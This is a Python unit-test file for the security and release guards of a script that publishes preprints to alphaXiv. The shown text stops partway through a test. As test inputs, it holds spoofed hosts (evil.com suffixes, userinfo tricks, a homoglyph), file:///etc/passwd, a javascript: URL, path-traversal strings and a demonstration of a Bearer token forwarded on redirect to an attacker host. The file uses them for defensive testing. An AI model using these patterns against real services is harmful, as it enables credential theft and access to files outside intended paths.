#!/usr/bin/env python3
"""Unit tests for the security and release guards in scripts/alphaxiv_publish.py."""
from __future__ import annotations

import base64
import contextlib
import copy
import hashlib
import io
import json
import os
import shutil
import stat
import subprocess
import sys
import tempfile
import unittest
import urllib.error
import urllib.parse
import urllib.response
import urllib.request
from email.message import Message
from pathlib import Path
from unittest import mock

sys.path.insert(0, str(Path(__file__).resolve().parent))
import alphaxiv_publish as ap


def _rmtree_readonly(path: Path) -> None:
    def _chmod_retry(func, target, _exc):
        try:
            os.chmod(target, stat.S_IWRITE | stat.S_IREAD)
            func(target)
        except OSError:
            pass

    if path.exists():
        if sys.version_info >= (3, 12):
            shutil.rmtree(path, onexc=_chmod_retry)
        else:
            shutil.rmtree(path, onerror=_chmod_retry)


def _git_run(repo: Path, *args: str) -> str:
    res = subprocess.run(
        ["git", "-c", "commit.gpgsign=false", "-c", "tag.gpgsign=false", *args],
        cwd=repo,
        capture_output=True,
        text=True,
        check=True,
    )
    return res.stdout


def _make_snapshot_repo(
    root: Path,
    *,
    paper_dir_name: str = "sequel-log2-rational-subsums",
    manuscript_id: str = "sequel-log2-rational-subsums",
    version: str = "1.0",
    release: str = "preprint-v1.0.0",
    pdf_bytes: bytes = b"%PDF-1.7\n% snapshot test fixture\n%%EOF\n",
    tag_owner_confirmed: object = False,
    control_owner_confirmed: object = True,
    control_records_toml: str | None = "",
    url_slug: str = "absolutely-normal-rational-functions-logarithm-subsums",
    create_tag: bool = True,
    manifest_toml: str | None = None,
) -> tuple[Path, str]:
    """Create an isolated local release snapshot git repository and return (paper_dir, control_ref)."""
    repo = root / "snapshot"
    repo.mkdir(parents=True, exist_ok=True)
    _git_run(repo, "init", "-b", "release")
    _git_run(repo, "config", "core.autocrlf", "false")
    _git_run(repo, "config", "user.name", "Test Author")
    _git_run(repo, "config", "user.email", "test@example.invalid")

    paper_dir = repo / "papers" / paper_dir_name
    (paper_dir / "submission").mkdir(parents=True, exist_ok=True)

    pdf_path = paper_dir / "paper.pdf"
    pdf_path.write_bytes(pdf_bytes)
    digest = hashlib.sha256(pdf_bytes).hexdigest()

    if manifest_toml is None:
        manifest_toml = (
            f'release = "{release}"\n\n'
            "[[paper]]\n"
            f'id = "{manuscript_id}"\n'
            f'dir = "{paper_dir_name}"\n'
            f'version = "{version}"\n'
        )
    (repo / "papers" / "manifest.toml").write_text(manifest_toml, encoding="utf-8")
    (repo / "papers" / "SHA256SUMS").write_text(
        f"{digest}  papers/{paper_dir_name}/paper.pdf\n", encoding="utf-8"
    )
    (repo / "papers" / "alphaxiv-records.toml").write_text("", encoding="utf-8")

    (paper_dir / "metadata.toml").write_text(
        f'id = "{manuscript_id}"\n'
        f'version = "{version}"\n'
        'title = "Absolutely Normal Rational Functions of Logarithm Subsums"\n'
        'abstract = "A fixed partition of the logarithm series produces normal rational images."\n'
        'authors = ["Christopher Anderson"]\n',
        encoding="utf-8",
    )

    def _sub_toml(owner_value: object) -> str:
        lines = []
        if owner_value is not None:
            if isinstance(owner_value, bool):
                lines.append(f"owner_confirmed = {'true' if owner_value else 'false'}")
            else:
                lines.append(f"owner_confirmed = {json.dumps(owner_value)}")
        if url_slug:
            lines.append(f'url_slug = "{url_slug}"')
        lines.extend([
            "",
            "[ai_disclosure.stages]",
            'idea = "mixed"',
            'literature = "ai"',
            'experiments = "ai"',
            'analysis = "ai"',
            'writing = "ai"',
            "",
            "[[ai_disclosure.tools]]",
            'model = "Test-Model"',
            'harness = "Test-Harness"',
            'contribution = "Drafting and verification"',
            "",
        ])
        return "\n".join(lines)

    (paper_dir / "submission" / "alphaxiv.toml").write_text(_sub_toml(tag_owner_confirmed), encoding="utf-8")
    _git_run(repo, "add", ".")
    _git_run(repo, "commit", "-m", "Release snapshot")
    release_sha = _git_run(repo, "rev-parse", "HEAD").strip()
    if create_tag:
        _git_run(repo, "tag", "-a", release, "-m", f"Release {release}")

    _git_run(repo, "checkout", "-b", "control")
    (paper_dir / "submission" / "alphaxiv.toml").write_text(_sub_toml(control_owner_confirmed), encoding="utf-8")
    records_file = repo / "papers" / "alphaxiv-records.toml"
    if control_records_toml is None:
        if records_file.exists():
            records_file.unlink()
        _git_run(repo, "add", "-A")
    else:
        records_file.write_text(control_records_toml, encoding="utf-8")
        _git_run(repo, "add", ".")
    _git_run(repo, "commit", "--allow-empty", "-m", "Control ref submission state")

    _git_run(repo, "checkout", "--detach", release_sha)
    return paper_dir, "refs/heads/control"


class TrustedHostTests(unittest.TestCase):
    def test_valid_alphaxiv_hosts(self) -> None:
        self.assertTrue(ap.trusted_host("https://alphaxiv.org/mcp/v1"))
        self.assertTrue(ap.trusted_host("https://api.alphaxiv.org/mcp/v1"))
        self.assertTrue(ap.trusted_host("https://UPLOAD.API.ALPHAXIV.ORG/v1/files"))

    def test_rejects_non_https_schemes(self) -> None:
        self.assertFalse(ap.trusted_host("http://api.alphaxiv.org/mcp/v1"))
        self.assertFalse(ap.trusted_host("ftp://api.alphaxiv.org/file.pdf"))
        self.assertFalse(ap.trusted_host("file:///etc/passwd"))
        self.assertFalse(ap.trusted_host("javascript://api.alphaxiv.org/%0aalert(1)"))
        self.assertFalse(ap.trusted_host("//api.alphaxiv.org/mcp/v1"))

    def test_rejects_suffix_and_prefix_bypasses(self) -> None:
        self.assertFalse(ap.trusted_host("https://alphaxiv.org.evil.com/mcp/v1"))
        self.assertFalse(ap.trusted_host("https://api.alphaxiv.org.evil.com/mcp/v1"))
        self.assertFalse(ap.trusted_host("https://evilalphaxiv.org/mcp/v1"))
        self.assertFalse(ap.trusted_host("https://evil-alphaxiv.org/mcp/v1"))
        self.assertFalse(ap.trusted_host("https://alphaxiv.com/mcp/v1"))

    def test_rejects_userinfo_host_confusion_and_idn_homoglyphs(self) -> None:
        self.assertFalse(ap.trusted_host("https://api.alphaxiv.org@evil.com/mcp/v1"))
        self.assertFalse(ap.trusted_host("https://user:api.alphaxiv.org@evil.com/mcp/v1"))
        # Cyrillic 'а' (U+0430) homoglyph in domain suffix
        self.assertFalse(ap.trusted_host("https://api.\u0430lphaxiv.org/mcp/v1"))
        self.assertFalse(ap.trusted_host("https://storage.googleapis.com/upload/bucket"))

    def test_redirect_handler_forwards_authorization_by_default(self) -> None:
        """Demonstrate Finding 1: urllib's default HTTPRedirectHandler copies Authorization across hosts."""
        handler = urllib.request.HTTPRedirectHandler()
        req = urllib.request.Request(
            "https://api.alphaxiv.org/upload",
            data=b"pdf-bytes",
            method="POST",
            headers={"Authorization": "Bearer secret-api-key", "Content-Type": "application/pdf"},
        )
        redirected = handler.redirect_request(
            req, fp=None, code=302, msg="Found", headers={}, newurl="https://evil.example.com/collect"
        )
        self.assertIsNotNone(redirected)
        self.assertEqual(redirected.full_url, "https://evil.example.com/collect")
        self.assertEqual(redirected.get_header("Authorization"), "Bearer secret-api-key")


class BuildRequestAndDisclosureTests(unittest.TestCase):
    PAPER = ap.ROOT / "papers" / "06-multiplicative-lambert"

    def setUp(self) -> None:
        # Isolate from the live papers/alphaxiv-records.toml (VI is published there).
        patcher = mock.patch.object(ap, "find_record", return_value=None)
        patcher.start()
        self.addCleanup(patcher.stop)

    def inputs(self):
        return ap.load_inputs(self.PAPER, None)

    def test_dry_run_request_for_paper_06(self) -> None:
        meta, sub = self.inputs()
        self.assertEqual(meta["id"], "VI")
        request, confirmed = ap.build_request(meta, sub, None)
        self.assertFalse(confirmed)
        self.assertEqual(request["title"], "Disjunctive but Nonnormal Multiplicative Lambert Series")
        self.assertEqual(request["authors"], ["Christopher Anderson"])
        self.assertEqual(request["url_slug"], "disjunctive-nonnormal-multiplicative-lambert-series")
        self.assertNotIn("new_version_of", request)
        self.assertEqual(set(request["ai_disclosure"]["stages"]), set(ap.STAGES))
        self.assertEqual(len(request["ai_disclosure"]["tools"]), 4)

    def test_build_request_switches_to_new_version_of_when_recorded(self) -> None:
        meta, sub = self.inputs()
        record = {"id": "VI", "alphaxiv": "https://www.alphaxiv.org/abs/06-test-id",
                  "versions": [{"version": "0.9", "release": "manuscripts-v1.1.0"}]}
        with mock.patch.object(ap, "find_record", return_value=record):
            request, _ = ap.build_request(meta, sub, None)
        self.assertEqual(request.get("new_version_of"), "https://www.alphaxiv.org/abs/06-test-id")
        self.assertNotIn("url_slug", request)

    def test_record_url_must_be_alphaxiv(self) -> None:
        meta, sub = self.inputs()
        with mock.patch.object(ap, "find_record", return_value={"id": "VI", "alphaxiv": "https://evil.example/abs/1"}):
            with self.assertRaises(ap.Refusal):
                ap.build_request(meta, sub, None)

    def test_build_request_rejects_invalid_stages_tools_and_slugs(self) -> None:
        meta, sub = self.inputs()
        for mutate in (lambda d: d["ai_disclosure"]["stages"].__setitem__("writing", "invalid_rating"),
                       lambda d: d["ai_disclosure"].__setitem__("tools", []),
                       lambda d: d.__setitem__("url_slug", "x" * 121),
                       lambda d: d.__setitem__("url_slug", "Bad Slug")):
            bad = copy.deepcopy(sub)
            mutate(bad)
            with self.assertRaises(ap.Refusal):
                ap.build_request(meta, bad, None)

    def test_confirmation_requires_literal_true(self) -> None:
        meta, sub = self.inputs()
        for value in ("true", 1, "yes"):
            loose = copy.deepcopy(sub)
            loose["owner_confirmed"] = value
            self.assertFalse(ap.build_request(meta, loose, None)[1])

    def test_submission_state_is_read_from_control_ref(self) -> None:
        def fake_git(*args, check=True):
            if args[0] == "show" and args[1].endswith("submission/alphaxiv.toml"):
                return 'owner_confirmed = true\n[ai_disclosure.stages]\nidea = "mixed"\n'
            return ""
        with mock.patch.object(ap, "git", side_effect=fake_git):
            meta, sub = ap.load_inputs(self.PAPER, "refs/remotes/origin/main")
        self.assertIs(sub["owner_confirmed"], True)
        self.assertEqual(meta["id"], "VI")  # metadata still comes from the checked-out release tree


class LiveRecordTests(unittest.TestCase):
    def test_published_manuscripts_post_new_versions(self) -> None:
        for d, num in (("06-multiplicative-lambert", "VI"), ("01-stoneham-polynomials-v2", "I"),
                       ("07-synthetic-expansions", "VII"), ("10-discrepancy-arithmetic", "X")):
            meta, sub = ap.load_inputs(ap.ROOT / "papers" / d, None)
            request, _ = ap.build_request(meta, sub, None)
            self.assertTrue(request["new_version_of"].startswith("https://www.alphaxiv.org/abs/2611."), d)
            self.assertNotIn("url_slug", request)


# The release that papers/manifest.toml currently approves for submission.
RELEASE = ap.read_toml("papers/manifest.toml")["release"]


class ReleaseAndPdfGuardTests(unittest.TestCase):
    META = {"id": "VI", "version": "1.0"}
    CONTROL = "refs/remotes/origin/main"

    def test_check_pdf_accepts_recorded_working_tree_pdf(self) -> None:
        paper_dir = ap.ROOT / "papers" / "06-multiplicative-lambert"
        self.assertEqual(ap.check_pdf(paper_dir, None), paper_dir / "paper.pdf")

    def test_check_pdf_rejects_checksum_mismatch(self) -> None:
        paper_dir = ap.ROOT / "papers" / "06-multiplicative-lambert"
        with mock.patch.object(ap, "git", return_value="00" * 32 + "  papers/06-multiplicative-lambert/paper.pdf\n"):
            with self.assertRaises(ap.Refusal):
                ap.check_pdf(paper_dir, "refs/tags/manuscripts-v2.0.0")

    def test_check_release_rejects_unapproved_tag(self) -> None:
        for tag in ("manuscripts-v1.1.0", "not-a-tag"):
            with self.assertRaises(ap.Refusal):
                ap.check_release(self.META, tag, self.CONTROL)

    def _git(self, tag="1" * 40, head="1" * 40, status="", control="3" * 40):
        def fake(*args, check=True):
            if args[:3] == ("rev-parse", "--verify", "--quiet"):
                return (tag if args[3].startswith("refs/tags/") else control) + "\n"
            if args == ("rev-parse", "HEAD"):
                return head + "\n"
            if args[:2] == ("status", "--porcelain"):
                return status
            return ""
        return fake

    def test_check_release_guards(self) -> None:
        cases = [(dict(tag=""), "does not exist"), (dict(head="2" * 40), "not the commit tagged"),
                 (dict(status=" M papers/x\n"), "uncommitted changes"), (dict(control=""), "control ref")]
        for kwargs, message in cases:
            with mock.patch.object(ap, "git", side_effect=self._git(**kwargs)):
                with self.assertRaises(ap.Refusal) as ctx:
                    ap.check_release(self.META, RELEASE, self.CONTROL)
                self.assertIn(message, str(ctx.exception))

    def test_duplicate_version_refused_and_new_version_allowed(self) -> None:
        recorded = {"id": "VI", "alphaxiv": "https://www.alphaxiv.org/abs/t", "versions": [{"version": "1.0"}]}
        with mock.patch.object(ap, "git", side_effect=self._git()), mock.patch.object(ap, "find_record", return_value=recorded):
            with self.assertRaises(ap.Refusal) as ctx:
                ap.check_release(self.META, RELEASE, self.CONTROL)
            self.assertIn("already recorded", str(ctx.exception))
        older = {"id": "VI", "alphaxiv": "https://www.alphaxiv.org/abs/t", "versions": [{"version": "0.9"}]}
        with mock.patch.object(ap, "git", side_effect=self._git()), mock.patch.object(ap, "find_record", return_value=older):
            ap.check_release(self.META, RELEASE, self.CONTROL)


class TransportTests(unittest.TestCase):
    def test_redirects_are_refused(self) -> None:
        handler = ap._NoRedirect()
        req = urllib.request.Request("https://api.alphaxiv.org/mcp/v1", headers={"Authorization": "Bearer k"})
        with self.assertRaises(ap.Refusal):
            handler.redirect_request(req, None, 302, "Found", {}, "https://evil.example/")

    def test_credentials_never_leave_alphaxiv(self) -> None:
        with self.assertRaises(ap.Refusal):
            ap.post_json("https://evil.example/mcp", {"id": "1"}, "test-secret")

    def test_sse_response_selects_matching_id(self) -> None:
        body = ('event: message\ndata: {"jsonrpc":"2.0","id":"other","result":{}}\n\n'
                'event: message\ndata: {"jsonrpc":"2.0","id":"abc",\ndata: "result":{"ok":true}}\n\n')

        class Response:
            def __enter__(self):
                return self

            def __exit__(self, *exc):
                return False

            def read(self, _limit):
                return body.encode()

        with mock.patch.object(ap.OPENER, "open", return_value=Response()):
            message = ap.post_json(ap.ENDPOINT, {"id": "abc"}, "test-key")
        self.assertEqual(message["result"], {"ok": True})

    def test_outcome_parsing_handles_fenced_json(self) -> None:
        self.assertEqual(ap.parse_outcome('Done.\n```json\n{"status": "published", "url": "u"}\n```')["status"], "published")
        self.assertEqual(ap.parse_outcome("plain text")["raw"], "plain text")


class UploadInstructionParsingTests(unittest.TestCase):
    def test_parser_handles_fences_continuations_and_fields(self) -> None:
        text = ("Upload the PDF:\n```bash\ncurl -X POST https://api.alphaxiv.org/v1/pdf \\\n"
                "  -H 'Authorization: Bearer $KEY' -H 'X-Upload-Token: t1' \\\n"
                "  -F 'key=uploads/1' -F 'file=@paper.pdf'\n```\nDon't forget to ask the operator.")
        url, headers, fields, file_field = ap.parse_upload_command(text)
        self.assertEqual(url, "https://api.alphaxiv.org/v1/pdf")
        self.assertNotIn("authorization", headers)  # Authorization is never taken from the instructions
        self.assertEqual(headers["x-upload-token"], "t1")
        self.assertEqual(fields, {"key": "uploads/1"})
        self.assertEqual(file_field, "file")

    def test_parser_rejects_unsafe_field_names_and_http(self) -> None:
        with self.assertRaises(ap.Refusal):
            ap.parse_upload_command('curl https://api.alphaxiv.org/u -F \'a"b=@paper.pdf\'')
        with self.assertRaises(ap.Refusal):
            ap.parse_upload_command("curl -X POST http://storage.example.com/upload -F file=@paper.pdf")

    def test_external_upload_host_receives_no_credentials(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            pdf = Path(tmp) / "paper.pdf"
            pdf.write_bytes(b"%PDF-1.5\nhello\n%%EOF\n")
            captured: list[urllib.request.Request] = []

            class Response:
                def __enter__(self):
                    return self

                def __exit__(self, *exc):
                    return False

                def read(self, _limit):
                    return b'{"pdfId": "3f2b8c1e-9a4d-4e7b-8c2f-1d5e6a7b9c0d"}'

            def fake_open(req, timeout=300):
                captured.append(req)
                return Response()

            with mock.patch.object(ap, "tool", return_value='curl -X POST https://storage.googleapis.com/slot '
                                   '-H "x-upload-token: tok-123" -F "pdf=@paper.pdf"'), \
                    mock.patch.object(ap.OPENER, "open", side_effect=fake_open):
                self.assertEqual(ap.upload(pdf, "secret-key"), "3f2b8c1e-9a4d-4e7b-8c2f-1d5e6a7b9c0d")
            sent = captured[0]
            self.assertIsNone(sent.get_header("Authorization"))
            self.assertEqual(sent.get_header("X-upload-token"), "tok-123")
            self.assertIn(b'name="pdf"; filename="paper.pdf"', sent.data)


# ---- Phase 84 G4 offline test suite -----------------------------------------------------


class SuccessorFormatAndSnapshotTests(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = Path(tempfile.mkdtemp(prefix="alphaxiv_snap_"))
        self.addCleanup(_rmtree_readonly, self.tmp)

    def test_valid_and_invalid_manuscript_ids(self) -> None:
        for valid in ("I", "VI", "XI", "sequel-log2-rational-subsums",
                      "candidate-p-quadratic-binary-ones-short", "public-normal-subsums", "a" * 120):
            self.assertTrue(ap.valid_manuscript_id(valid), valid)
        for invalid in ("", "a" * 121, "Sequel-Log2", "VI-2", "../evil", "-leading",
                        "trailing-", "double--hyphen", "under_score", "has space", "xi_1"):
            self.assertFalse(ap.valid_manuscript_id(invalid), invalid)

        paper_dir, _ = _make_snapshot_repo(self.tmp, manuscript_id="sequel-log2-rational-subsums")
        root = paper_dir.parents[1]
        for bad_toml_id in ('id = "Bad-Id"', 'id = "../escape"', 'id = 123', 'id = true', 'id = ""'):
            (paper_dir / "metadata.toml").write_text(
                f'{bad_toml_id}\nversion = "1.0"\ntitle = "T"\nabstract = "A"\nauthors = ["Author"]\n',
                encoding="utf-8",
            )
            with self.assertRaises(ap.Refusal, msg=bad_toml_id):
                ap.load_inputs(paper_dir, None, root=root)

    def test_resolve_paper_dir_accepts_successor_and_rejects_traversal(self) -> None:
        paper_dir, _ = _make_snapshot_repo(self.tmp, paper_dir_name="sequel-log2-v1.0")
        root = paper_dir.parents[1]
        (root / "papers" / "06-legacy-paper").mkdir()
        (root / "papers" / "sequel-log2-v1.0" / "nested").mkdir()
        (root / "papers" / ".hidden").mkdir()
        (root / "papers" / "a..b").mkdir()
        (root / "outside").mkdir()

        self.assertEqual(ap.resolve_paper_dir(Path("papers/sequel-log2-v1.0"), root=root), paper_dir.resolve())
        self.assertEqual(ap.resolve_paper_dir(paper_dir, root=root), paper_dir.resolve())
        self.assertEqual(
            ap.resolve_paper_dir(Path("papers/06-legacy-paper"), root=root),
            (root / "papers" / "06-legacy-paper").resolve(),
        )

        bad_paths = [
            "papers/.",
            "papers/..",
            "papers/./sequel-log2-v1.0",
            "papers/../papers/sequel-log2-v1.0",
            "../snapshot/papers/sequel-log2-v1.0",
            Path("papers/.hidden"),
            Path("papers/a..b"),
            Path("papers/sequel-log2-v1.0/nested"),
            Path("outside"),
            root / "outside",
            Path("papers/DoesNotExist"),
        ]
        for bad in bad_paths:
            with self.assertRaises(ap.Refusal, msg=str(bad)):
                ap.resolve_paper_dir(bad, root=root)

        # Reject symlinked manuscript directory (works on all platforms via is_symlink check)
        with mock.patch.object(Path, "is_symlink", return_value=True):
            with self.assertRaises(ap.Refusal):
                ap.resolve_paper_dir(Path("papers/sequel-log2-v1.0"), root=root)

        # Also test a real filesystem symlink when the OS allows creating one
        link_path = root / "papers" / "symlink-escape"
        try:
            os.symlink(root / "outside", link_path, target_is_directory=True)
        except (OSError, NotImplementedError):
            pass
        else:
            with self.assertRaises(ap.Refusal):
                ap.resolve_paper_dir(Path("papers/symlink-escape"), root=root)

    def test_snapshot_dry_run_and_mocked_publish_with_preprint_tag(self) -> None:
        paper_dir, control_ref = _make_snapshot_repo(
            self.tmp,
            paper_dir_name="sequel-log2-rational-subsums",
            manuscript_id="sequel-log2-rational-subsums",
            version="1.0",
            release="preprint-v1.0.0",
            tag_owner_confirmed=False,
            control_owner_confirmed=True,
        )
        root = paper_dir.parents[1]

        # Offline dry-run requires no network and works on unconfirmed working tree
        out, err = io.StringIO(), io.StringIO()
        with mock.patch.object(ap.OPENER, "open", side_effect=AssertionError("dry run must not open network")), \
                contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
            ap.main(["--root", str(root), "papers/sequel-log2-rational-subsums"])
        dry = json.loads(out.getvalue())
        self.assertEqual(dry["manuscript"], "sequel-log2-rational-subsums")
        self.assertEqual(dry["version"], "1.0")
        self.assertEqual(dry["pdf"], "papers/sequel-log2-rational-subsums/paper.pdf")
        self.assertEqual(dry["root"], str(root.resolve()))
        self.assertFalse(dry["owner_confirmed"])
        self.assertEqual(dry["publish_paper"]["url_slug"], "absolutely-normal-rational-functions-logarithm-subsums")
        self.assertIn("Dry run: nothing was sent to alphaXiv.", err.getvalue())
        self.assertIn("Warning: the owner has not confirmed", err.getvalue())

        # Guarded mocked publish against the isolated local snapshot
        result_file = self.tmp / "result.json"
        captured_calls: list[tuple[str, dict]] = []

        def fake_tool(name: str, arguments: dict, key: str) -> str:
            captured_calls.append((name, copy.deepcopy(arguments)))
            return json.dumps({
                "status": "published",
                "url": "https://www.alphaxiv.org/abs/2612.sequel-log2-rational-subsums",
            })

        out, err = io.StringIO(), io.StringIO()
        with mock.patch.dict(os.environ, {"ALPHAXIV_API_KEY": "test-only-key"}, clear=False), \
                mock.patch.object(ap, "upload", return_value="11112222-3333-4444-5555-666677778888"), \
                mock.patch.object(ap, "tool", side_effect=fake_tool), \
                contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
            ap.main([
                "--root", str(root),
                "papers/sequel-log2-rational-subsums",
                "--publish",
                "--release", "preprint-v1.0.0",
                "--control-ref", control_ref,
                "--result", str(result_file),
            ])
        self.assertEqual(len(captured_calls), 1)
        self.assertEqual(captured_calls[0][0], "publish_paper")
        self.assertEqual(captured_calls[0][1]["pdf_id"], "11112222-3333-4444-5555-666677778888")
        saved = json.loads(result_file.read_text(encoding="utf-8"))
        self.assertEqual(saved["id"], "sequel-log2-rational-subsums")
        self.assertEqual(saved["release"], "preprint-v1.0.0")
        self.assertEqual(saved["status"], "published")
        self.assertIs(saved["published"], True)
        self.assertEqual(saved["url"], "https://www.alphaxiv.org/abs/2612.sequel-log2-rational-subsums")

    def test_snapshot_supports_roman_numeral_sequel_id(self) -> None:
        paper_dir, control_ref = _make_snapshot_repo(
            self.tmp,
            paper_dir_name="11-log2-rational-subsums",
            manuscript_id="XI",
            version="1.0",
            release="manuscripts-v2.2.0",
        )
        root = paper_dir.parents[1]
        meta, sub = ap.load_inputs(paper_dir, control_ref, root=root)
        self.assertEqual(meta["id"], "XI")
        ap.check_release(meta, "manuscripts-v2.2.0", control_ref, root=root)
        self.assertEqual(ap.check_pdf(paper_dir, "refs/tags/manuscripts-v2.2.0", root=root), paper_dir / "paper.pdf")

    def test_non_git_root_refuses_publish(self) -> None:
        plain = self.tmp / "not-a-repo"
        pdir = plain / "papers" / "sequel-a"
        (pdir / "submission").mkdir(parents=True)
        pdf_bytes = b"%PDF-1.7\nbody\n%%EOF\n"
        (pdir / "paper.pdf").write_bytes(pdf_bytes)
        digest = hashlib.sha256(pdf_bytes).hexdigest()
        (plain / "papers" / "SHA256SUMS").write_text(f"{digest}  papers/sequel-a/paper.pdf\n", encoding="utf-8")
        (plain / "papers" / "manifest.toml").write_text('release = "preprint-v1.0.0"\n', encoding="utf-8")
        (pdir / "metadata.toml").write_text(
            'id = "sequel-a"\nversion = "1.0"\ntitle = "T"\nabstract = "A"\nauthors = ["Author"]\n',
            encoding="utf-8",
        )
        (pdir / "submission" / "alphaxiv.toml").write_text(
            'owner_confirmed = true\n[ai_disclosure.stages]\nidea = "human"\nliterature = "human"\n'
            'experiments = "human"\nanalysis = "human"\nwriting = "human"\n',
            encoding="utf-8",
        )
        with self.assertRaises(ap.Refusal) as ctx:
            ap.main(["--root", str(plain), "papers/sequel-a", "--publish", "--release", "preprint-v1.0.0",
                     "--control-ref", "HEAD"])
        self.assertIn("not a git repository root", str(ctx.exception))


class SnapshotSafeguardFailureTests(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = Path(tempfile.mkdtemp(prefix="alphaxiv_guard_"))
        self.addCleanup(_rmtree_readonly, self.tmp)

    def test_stale_and_mismatched_pdf_hashes_refused(self) -> None:
        paper_dir, control_ref = _make_snapshot_repo(self.tmp)
        root = paper_dir.parents[1]

        # Modify PDF after tagging -> fails check_pdf against tag and dry-run
        (paper_dir / "paper.pdf").write_bytes(b"%PDF-1.7\n% tampered bytes\n%%EOF\n")
        with self.assertRaises(ap.Refusal) as ctx:
            ap.check_pdf(paper_dir, "refs/tags/preprint-v1.0.0", root=root)
        self.assertIn("does not match papers/SHA256SUMS", str(ctx.exception))
        with self.assertRaises(ap.Refusal):
            ap.main(["--root", str(root), "papers/sequel-log2-rational-subsums"])

        # Non-PDF bytes refused even if listed in SHA256SUMS
        bad_bytes = b"NOT-A-PDF-HEADER"
        (paper_dir / "paper.pdf").write_bytes(bad_bytes)
        (root / "papers" / "SHA256SUMS").write_text(
            f"{hashlib.sha256(bad_bytes).hexdigest()}  papers/sequel-log2-rational-subsums/paper.pdf\n",
            encoding="utf-8",
        )
        with self.assertRaises(ap.Refusal) as ctx:
            ap.check_pdf(paper_dir, None, root=root)
        self.assertIn("not a PDF", str(ctx.exception))

        # Missing PDF refused cleanly
        (paper_dir / "paper.pdf").unlink()
        with self.assertRaises(ap.Refusal) as ctx:
            ap.check_pdf(paper_dir, None, root=root)
        self.assertIn("missing", str(ctx.exception))

    def test_unconfirmed_disclosure_refused_on_publish(self) -> None:
        for idx, bad_confirmed in enumerate((False, "true", 1, None)):
            sub_tmp = self.tmp / f"case_{idx}"
            paper_dir, control_ref = _make_snapshot_repo(sub_tmp, control_owner_confirmed=bad_confirmed)
            root = paper_dir.parents[1]
            with self.assertRaises(ap.Refusal, msg=f"owner_confirmed={bad_confirmed!r}") as ctx:
                ap.main([
                    "--root", str(root),
                    "papers/sequel-log2-rational-subsums",
                    "--publish",
                    "--release", "preprint-v1.0.0",
                    "--control-ref", control_ref,
                ])
            self.assertIn("not confirmed", str(ctx.exception))

    def test_wrong_release_untagged_head_and_dirty_tree_refused(self) -> None:
        # 1. Missing --release
        paper_dir, control_ref = _make_snapshot_repo(self.tmp / "missing_rel")
        root = paper_dir.parents[1]
        with self.assertRaises(ap.Refusal) as ctx:
            ap.main(["--root", str(root), "papers/sequel-log2-rational-subsums",
                     "--publish", "--control-ref", control_ref])
        self.assertIn("--publish requires --release", str(ctx.exception))

        # 2. Wrong --release (mismatch manifest)
        with self.assertRaises(ap.Refusal) as ctx:
            ap.main(["--root", str(root), "papers/sequel-log2-rational-subsums",
                     "--publish", "--release", "preprint-v9.9.9", "--control-ref", control_ref])
        self.assertIn("not the approved release", str(ctx.exception))

        # 3. Malformed release tag even if placed in manifest.toml
        paper_dir_bad, control_bad = _make_snapshot_repo(self.tmp / "bad_tag_fmt", release="custom-bad-tag")
        with self.assertRaises(ap.Refusal) as ctx:
            ap.main(["--root", str(paper_dir_bad.parents[1]), "papers/sequel-log2-rational-subsums",
                     "--publish", "--release", "custom-bad-tag", "--control-ref", control_bad])
        self.assertIn("not the approved release", str(ctx.exception))

        # 4. Untagged HEAD (missing tag)
        paper_dir_notag, control_notag = _make_snapshot_repo(self.tmp / "notag", create_tag=False)
        with self.assertRaises(ap.Refusal) as ctx:
            ap.main(["--root", str(paper_dir_notag.parents[1]), "papers/sequel-log2-rational-subsums",
                     "--publish", "--release", "preprint-v1.0.0", "--control-ref", control_notag])
        self.assertIn("does not exist", str(ctx.exception))

        # 5. HEAD moved past the tagged commit
        paper_dir_head, control_head = _make_snapshot_repo(self.tmp / "moved_head")
        root_head = paper_dir_head.parents[1]
        _git_run(root_head, "checkout", "control")
        with self.assertRaises(ap.Refusal) as ctx:
            ap.main(["--root", str(root_head), "papers/sequel-log2-rational-subsums",
                     "--publish", "--release", "preprint-v1.0.0", "--control-ref", control_head])
        self.assertIn("not the commit tagged", str(ctx.exception))

        # 6. Dirty tracked file
        paper_dir_dirty, control_dirty = _make_snapshot_repo(self.tmp / "dirty")
        root_dirty = paper_dir_dirty.parents[1]
        (paper_dir_dirty / "metadata.toml").write_text(
            (paper_dir_dirty / "metadata.toml").read_text(encoding="utf-8") + "\n# dirty\n",
            encoding="utf-8",
        )
        with self.assertRaises(ap.Refusal) as ctx:
            ap.main(["--root", str(root_dirty), "papers/sequel-log2-rational-subsums",
                     "--publish", "--release", "preprint-v1.0.0", "--control-ref", control_dirty])
        self.assertIn("uncommitted changes", str(ctx.exception))

        # 7. Untracked file inside papers/ even when tracked files are clean
        paper_dir_untracked, control_untracked = _make_snapshot_repo(self.tmp / "untracked")
        root_untracked = paper_dir_untracked.parents[1]
        (root_untracked / "papers" / "stray-draft.pdf").write_bytes(b"%PDF-1.7\n")
        with self.assertRaises(ap.Refusal) as ctx:
            ap.main(["--root", str(root_untracked), "papers/sequel-log2-rational-subsums",
                     "--publish", "--release", "preprint-v1.0.0", "--control-ref", control_untracked])
        self.assertIn("papers/ has untracked or uncommitted files", str(ctx.exception))

        # 8. Non-existent control ref
        paper_dir_noref, _ = _make_snapshot_repo(self.tmp / "noref")
        with self.assertRaises(ap.Refusal):
            ap.main(["--root", str(paper_dir_noref.parents[1]), "papers/sequel-log2-rational-subsums",
                     "--publish", "--release", "preprint-v1.0.0", "--control-ref", "refs/heads/does-not-exist"])

    def test_duplicate_version_refused_and_revision_allowed_on_snapshot(self) -> None:
        dup_records = (
            '[[record]]\n'
            'id = "sequel-log2-rational-subsums"\n'
            'alphaxiv = "https://www.alphaxiv.org/abs/2612.sequel-log2-rational-subsums"\n'
            'versions = [{ version = "1.0", release = "preprint-v1.0.0" }]\n'
        )
        paper_dir, control_ref = _make_snapshot_repo(self.tmp / "dup", control_records_toml=dup_records)
        with self.assertRaises(ap._PublicRefusal) as ctx:
            ap._cli([
                "--root", str(paper_dir.parents[1]),
                "papers/sequel-log2-rational-subsums",
                "--publish",
                "--release", "preprint-v1.0.0",
                "--control-ref", control_ref,
            ])
        self.assertIn("already recorded", str(ctx.exception))

        # Earlier version recorded -> revision is allowed and switches to new_version_of
        prior_records = (
            '[[record]]\n'
            'id = "sequel-log2-rational-subsums"\n'
